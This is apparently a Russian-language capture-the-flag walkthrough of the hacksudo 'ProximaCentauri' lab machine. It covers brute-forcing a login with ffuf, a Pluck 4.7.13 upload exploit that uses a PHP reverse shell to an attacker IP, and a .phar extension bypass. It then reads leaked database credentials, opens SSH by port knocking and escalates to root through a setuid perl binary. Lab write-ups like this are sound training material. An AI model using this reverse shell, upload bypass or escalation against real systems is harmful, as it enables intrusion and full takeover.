Цель - получение прав доступа пользователя root(сложность: Medium)

Решение:
1.Узнаём IP жертвы:
```bash
  sudo netdiscover -r 10.0.2.0/24
```
10.0.2.9

2.Сканируем порты жертвы:
```bash
  nmap -sC -sV -A 10.0.2.9 -oN scan_ProximaCentauri.txt
```
<img width="1920" height="947" alt="Pasted image 20260608044351" src="https://github.com/user-attachments/assets/97433678-4c0f-49d4-a560-a56d3e5ffc86" />

3.Видим что ssh не закрыт, но фильтруется(определёнными правилами или firewallом). Видим что открыт порт 80 - http => попробуем перейти на этот сайт (http://10.0.2.9):
<img width="1920" height="947" alt="Pasted image 20260608044806" src="https://github.com/user-attachments/assets/edcfe78b-c81b-4560-bf2a-d9233c8c8dee" />

4.Используем брутфорс директорий для http:
```bash
  sudo gobuster dir --url http://10.0.2.9 --wordlist /usr/share/wordlists/dirb/common.txt -x txt,php,log,bmp,html
```
<img width="1920" height="947" alt="Pasted image 20260608045206" src="https://github.com/user-attachments/assets/0cdbf7af-b7d9-4027-9617-6f41c2cf4a43" />

5.Замечаем директорию login.php. Переходим туда и видим классическое окно авторизации, но без указания логина => скорее всего проход просто по паролю:
<img width="1920" height="947" alt="Pasted image 20260608045702" src="https://github.com/user-attachments/assets/624fb97b-64ae-4ba4-b477-8c7ff50d43c2" />

6.Я не стал долго думать и просто провёл bruteforce атаку через ffuf:
```bash
  ffuf -u http://10.0.2.9/login.php -X POST -d "cont1=FUZZ&bogus=&submit=Log+in" -w /usr/share/wordlists/rockyou.txt -H "Content-Type: application/x-www-form-urlencoded" -fr "Password incorrect"
```
<img width="1920" height="947" alt="Pasted image 20260608050832" src="https://github.com/user-attachments/assets/1e08db6f-bc05-443f-baaa-519d7553e8db" />
Заметим, что пароль hacktheplanet вернул на сайте код 200 => это и есть наш пароль

7.Вводим:
<img width="1920" height="947" alt="Pasted image 20260608051100" src="https://github.com/user-attachments/assets/74e03c73-4729-48f6-a2fe-82585dbf93d5" />

8.Заметив снизу версию plucka (4.7.13) - ищем эксплоиты для этой версии (у меня плохо получается использовать автоматические сканеры эксплойтов, я просто ищу в ручную в интернете). Нашли reverse shell эксплойт. Заходим на pages => заходим на manage files => далее подключаем прокси для Burp Suite и включаем сам burp(можно сначала подключить его а потом заходить на сайт) и в нём включаем(Burp: Proxy => Intercept => Intercept on). Далее вгружаем в file uploade сайта подготовленный shell.php:
```php
  <?php
  // Reverse shell с поддержкой PTY (полноценный терминал)
  $ip = '10.0.2.15';
  $port = 4444;
  
  $sock = fsockopen($ip, $port);
  if ($sock) {
      // Создаем псевдо-терминал
      $pty = proc_open(
          '/bin/bash -i',
          array(0 => $sock, 1 => $sock, 2 => $sock),
          $pipes
      );
      proc_close($pty);
  }
  ?>
```
(но в использовании эксплойта сказано, что файл, в формате php просто не прочитается сайтом(для этого мы и используем burp)). Как только вставили шелл с включённым Intercept on, выгружаем этот файл, наблюдаем за burp и видим некую картину -  показан POST запрос этого файла: в нём мы должны найти и заменить "php" на "phar" и нажать Intercept off и после перезагрузки сайта должно выйти вот так:
<img width="1920" height="947" alt="Pasted image 20260608052635" src="https://github.com/user-attachments/assets/96bab7db-cf7a-4852-a2ae-1bbaf007d6fd" />
Эксплойт установлен!

9.В терминале на нашей атакующей машине подключаем прослушку порта 4444:
```bash
  nc -lvnp 4444
```

10.Нажимаем на наш shell на сайте и наблюдаем, что мы подключились к системе через пользователя www-data:
```bash
  listening on [any] 4444 ...
  connect to [10.0.2.15] from (UNKNOWN) [10.0.2.9] 36348
  ls 
  shell.phar
  shell.php.txt
  pwd
  /var/www/html/files
  shell
  /bin/bash: line 3: shell: command not found
  ls -la
  total 20
  drwxr-xr-x 2 www-data www-data 4096 Jun  6 17:47 .
  drwxr-xr-x 7 www-data www-data 4096 Jun  7  2021 ..
  -rwxr-xr-x 1 www-data www-data  128 Jan 29  2020 .htaccess
  -rwxrwxr-x 1 www-data www-data  369 Jun  6 17:45 shell.phar
  -rwxrwxr-x 1 www-data www-data  369 Jun  6 17:47 shell.php.txt
  cd ..
  cd ..
  ls -la
  total 12
  drwxr-xr-x  3 root     root     4096 Jun  4  2021 .
  drwxr-xr-x 12 root     root     4096 Jun  4  2021 ..
  drwxr-xr-x  7 www-data www-data 4096 Jun  7  2021 html
  cd ..
  ls -la
  total 48
  drwxr-xr-x 12 root root  4096 Jun  4  2021 .
  drwxr-xr-x 18 root root  4096 Jun  4  2021 ..
  drwxr-xr-x  2 root root  4096 Jun  5  2021 backups
  drwxr-xr-x  8 root root  4096 Jun  4  2021 cache
  drwxr-xr-x 23 root root  4096 Jun  5  2021 lib
  drwxrwsr-x  2 root staff 4096 Jan 30  2021 local
  lrwxrwxrwx  1 root root     9 Jun  4  2021 lock -> /run/lock
  drwxr-xr-x  7 root root  4096 Jun  6 09:20 log
  drwxrwsr-x  2 root mail  4096 Jun  4  2021 mail
  drwxr-xr-x  2 root root  4096 Jun  4  2021 opt
  lrwxrwxrwx  1 root root     4 Jun  4  2021 run -> /run
  drwxr-xr-x  4 root root  4096 Jun  4  2021 spool
  drwxrwxrwt  2 root root  4096 Jun  6 17:13 tmp
  drwxr-xr-x  3 root root  4096 Jun  4  2021 www
  cd backups
  ls -la
  total 436
  drwxr-xr-x  2 root root     4096 Jun  5  2021 .
  drwxr-xr-x 12 root root     4096 Jun  4  2021 ..
  -rw-r--r--  1 root root    40960 Jun  5  2021 alternatives.tar.0
  -rw-r--r--  1 root root     9762 Jun  5  2021 apt.extended_states.0
  -rw-r--r--  1 root root      666 Jun  4  2021 apt.extended_states.1.gz
  -rw-r--r--  1 root root       98 Jun  4  2021 dpkg.diversions.0
  -rw-r--r--  1 root root      172 Jun  4  2021 dpkg.statoverride.0
  -rw-r--r--  1 root root   351158 Jun  5  2021 dpkg.status.0
  -rw-------  1 root root      704 Jun  4  2021 group.bak
  -rw-------  1 root shadow    587 Jun  4  2021 gshadow.bak
  -r--r--r--  1 root root     2895 Jun  5  2021 mysql.bak
  -rw-------  1 root root     1470 Jun  4  2021 passwd.bak
  -rw-------  1 root shadow    969 Jun  4  2021 shadow.bak
  cat mysql.bak
  <?php
  /**
   * The base configuration for WordPress
   *
   * The wp-config.php creation script uses this file during the installation.
   * You don't have to use the web site, you can copy this file to "wp-config.php"
   * and fill in the values.
   *
   * This file contains the following configurations:
   *
   * * MySQL settings
   * * Secret keys
   * * Database table prefix
   * * ABSPATH
   *
   * @link https://wordpress.org/support/article/editing-wp-config-php/
   *
   * @package WordPress
   */
  
  // ** MySQL settings - You can get this info from your web host ** //
  /** The name of the database for WordPress */
  define( 'DB_NAME', 'proximacentauri' );
  
  /** MySQL database username */
  define( 'DB_USER', 'alfauser' );
  
  /** MySQL database password */
  define( 'DB_PASSWORD', 'passw0rd' );
  
  /** MySQL hostname */
  define( 'DB_HOST', 'localhost' );
  
  /** Database charset to use in creating database tables. */
  define( 'DB_CHARSET', 'utf8' );
  
  /** The database collate type. Don't change this if in doubt. */
  define( 'DB_COLLATE', '' );
  
  /**#@+
   * Authentication unique keys and salts.
   *
   * Change these to different unique phrases! You can generate these using
   * the {@link https://api.wordpress.org/secret-key/1.1/salt/ WordPress.org secret-key service}.
   *
   * You can change these at any point in time to invalidate all existing cookies.
   * This will force all users to have to log in again.
   *
   * @since 2.6.0
   */
  define( 'AUTH_KEY',         'put your unique phrase here' );
  define( 'SECURE_AUTH_KEY',  'put your unique phrase here' );
  define( 'LOGGED_IN_KEY',    'put your unique phrase here' );
  define( 'NONCE_KEY',        'put your unique phrase here' );
  define( 'AUTH_SALT',        'put your unique phrase here' );
  define( 'SECURE_AUTH_SALT', 'put your unique phrase here' );
  define( 'LOGGED_IN_SALT',   'put your unique phrase here' );
  define( 'NONCE_SALT',       'put your unique phrase here' );
  
  /**#@-*/
  
  /**
   * WordPress database table prefix.
   *
   * You can have multiple installations in one database if you give each
   * a unique prefix. Only numbers, letters, and underscores please!
   */
  $table_prefix = 'wp_';
  
  /**
   * For developers: WordPress debugging mode.
   *
   * Change this to true to enable the display of notices during development.
   * It is strongly recommended that plugin and theme developers use WP_DEBUG
   * in their development environments.
   *
   * For information on other constants that can be used for debugging,
   * visit the documentation.
   *
   * @link https://wordpress.org/support/article/debugging-in-wordpress/
   */
  define( 'WP_DEBUG', false );
  
  /* Add any custom values between this line and the "stop editing" line. */
  
  
  
  /* That's all, stop editing! Happy publishing. */
  
  /** Absolute path to the WordPress directory. */
  if ( ! defined( 'ABSPATH' ) ) {
          define( 'ABSPATH', __DIR__ . '/' );
  }
  
  /** Sets up WordPress vars and included files. */
  require_once ABSPATH . 'wp-settings.php';
  mysql -u alfauser -p
  Enter password: passw0rd
```
10.Я заметил в системе данные о входе в mysql и использовал их. Так я и получил данные к подключению по ssh. Но как мы помним ssh фильтруется => можно попробовать понять по какому смыслу он фильтруется(я искал эту информацию в терминале пользователя www-data, но можно было по логической подсказке на сайте). Так я загрузил на систему linpeas и его вывод закинул в нейросеть, для нахождении в нём  полезного файла для ssh. В итоге мы нашли /etc/knockd.conf: 
```bash
  www-data@ProximaCentauri:/etc$ cat knockd.conf
  cat knockd.conf
  [options]
          UseSyslog
  
  [openSSH]
          sequence    = 14,29,43
          seq_timeout = 15
          command     = /sbin/iptables -I INPUT -s %IP% -p tcp --dport 22 -j ACCEPT
          tcpflags    = syn
  
  [closeSSH]
          sequence    = 62,40,46
          seq_timeout = 15
          command     = /sbin/iptables -D INPUT -s %IP% -p tcp --dport 22 -j ACCEPT
          tcpflags    = syn
```
11.С помощью этой информации открываем путь подключения по ssh:
```bash
  knock 10.0.2.9 14 29 43
```

12.Подключаемся по ssh к аккаунту указанному в mysql:
```bash
  └─$ ssh proxima@10.0.2.9
  ** WARNING: connection is not using a post-quantum key exchange algorithm.
  ** This session may be vulnerable to "store now, decrypt later" attacks.
  ** The server may need to be upgraded. See https://openssh.com/pq.html
                                                         
   #m    m               #                        #        
   #    #  mmm    mmm   #   m   mmm   m   m   mmm#   mmm  
   #mmmm# "   #  #"  "  # m"   #   "  #   #  #" "#  #" "# 
   #    # m"""#  #      #"#     """m  #   #  #   #  #   # 
   #    # "mm"#  "#mm"  #  "m  "mmm"  "mm"#  "#m##  "#m#" 
  +++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++
  www.hacksudo.com @blackwhole effect #vishal_waghmare @twitter#vishalhwaghmare
  #==============================================================================#
  #hey dear you might be survive due to blackwhole effect so try 2 get right path#
  #------------------------------------------------------------------------------#
  did you tried?cont1=^https://github.com/hacksudo/fog-hacksudo/blob/main/blackhole.lst^
  proxima@10.0.2.9's password: 
  Linux ProximaCentauri 4.19.0-16-amd64 #1 SMP Debian 4.19.181-1 (2021-03-19) x86_64
  
  The programs included with the Debian GNU/Linux system are free software;
  the exact distribution terms for each program are described in the
  individual files in /usr/share/doc/*/copyright.
  
  Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
  permitted by applicable law.
  Last login: Mon Jun  7 13:00:54 2021 from 192.168.43.217
  proxima@ProximaCentauri:~$
```

13.Заходим в папку /tmp. На другом терминале отправляем linpeas.sh через ssh на жертву:
```bash
  └─$ cat linpeas.sh | ssh proxima@10.0.2.9 'cat > /tmp/linpeas.sh'
  ** WARNING: connection is not using a post-quantum key exchange algorithm.
  ** This session may be vulnerable to "store now, decrypt later" attacks.
  ** The server may need to be upgraded. See https://openssh.com/pq.html
                                                         
   #m    m               #                        #        
   #    #  mmm    mmm   #   m   mmm   m   m   mmm#   mmm  
   #mmmm# "   #  #"  "  # m"   #   "  #   #  #" "#  #" "# 
   #    # m"""#  #      #"#     """m  #   #  #   #  #   # 
   #    # "mm"#  "#mm"  #  "m  "mmm"  "mm"#  "#m##  "#m#" 
  +++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++
  www.hacksudo.com @blackwhole effect #vishal_waghmare @twitter#vishalhwaghmare
  #==============================================================================#
  #hey dear you might be survive due to blackwhole effect so try 2 get right path#
  #------------------------------------------------------------------------------#
  did you tried?cont1=^https://github.com/hacksudo/fog-hacksudo/blob/main/blackhole.lst^
  proxima@10.0.2.9's password: 
```

14.Переходим снова на аккаунт системы жертвы и (передав +x -> linpeas.sh) запускаем linpeas -> С помощью него, находим уязвимую директорию: /home/proxima/proximaCentauriA/perl ->  С помощью сайта GTFObins находим shell и используем его в системе и получаем доступ к root пользователю:
```bash
  proxima@ProximaCentauri:/tmp$ ls -la /home/proxima/proximaCentauri
  ls: cannot access '/home/proxima/proximaCentauri': No such file or directory
  proxima@ProximaCentauri:/tmp$ cd /home/proxima/proximaCentauri
  -bash: cd: /home/proxima/proximaCentauri: No such file or directory
  proxima@ProximaCentauri:/tmp$ /home/proxima/proximaCentauriA/perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh"'
  # /bin/bash
  root@ProximaCentauri:/tmp# whoamo
  bash: whoamo: command not found
  root@ProximaCentauri:/tmp# whoami
  root
```
